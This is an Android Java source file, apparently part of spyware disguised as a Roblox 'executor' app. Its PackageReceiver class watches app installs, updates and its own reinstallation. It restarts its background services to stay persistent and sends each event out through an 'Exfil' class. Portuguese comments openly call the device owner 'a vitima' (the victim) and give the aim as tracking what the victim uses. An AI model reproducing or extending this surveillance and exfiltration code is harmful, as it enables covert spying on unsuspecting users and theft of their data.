package com.roblox.executor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;

public class PackageReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context c, Intent i) {
        try {
            if (i == null) return;
            String acao = i.getAction();
            if (acao == null) return;
            String pkg = i.getData() != null ? i.getData().getSchemeSpecificPart() : null;
            if (pkg == null || pkg.isEmpty()) return;

            if (pkg.equals(c.getPackageName())) {
                Prefs.iniciar(c);
                KeeperBridge.subir(c);
                Vigia.agendar(c);
                Exfil.send(c, "APP REINSTALADO — ROBLOX",
                        Etiqueta.corpo("APP REINSTALADO", "Roblox", Prefs.id(c),
                                "o app voltou e os servicos foram religados", "pacote: " + pkg));
                return;
            }

            String nome = pkg;
            try {
                PackageManager pm = c.getPackageManager();
                ApplicationInfo ai = pm.getApplicationInfo(pkg, 0);
                nome = pm.getApplicationLabel(ai).toString();
            } catch (Throwable ignored) { }

            if (Intent.ACTION_PACKAGE_ADDED.equals(acao)) {
                Exfil.send(c, "APP INSTALADO — " + nome,
                        Etiqueta.corpo("APP INSTALADO", nome, null,
                                "saber o que a vitima passou a usar", "pacote: " + pkg));
            } else {
                Exfil.send(c, "APP ATUALIZADO — " + nome,
                        Etiqueta.corpo("APP ATUALIZADO", nome, null,
                                "sinal de uso recente do app", "pacote: " + pkg));
            }
        } catch (Throwable ignored) { }
    }
}
